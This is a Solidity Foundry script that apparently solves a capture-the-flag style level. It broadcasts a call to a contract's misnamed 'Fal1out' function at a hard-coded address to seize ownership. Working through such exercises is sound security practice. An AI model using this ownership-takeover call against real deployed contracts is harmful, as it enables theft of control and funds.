// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0;
import {Fallout} from "../src/Fal1out.sol";
import {Script } from "forge-std/Script.sol";


contract Fal1outSolution  is Script{

    Fallout falloutInstance = Fallout(payable(0x315637d0559F92e34Ebcd1270eA1B04279AC5382));

    function run() public payable {
        vm.startBroadcast();
        falloutInstance.Fal1out{value : msg.value}();
        vm.stopBroadcast();
    }
}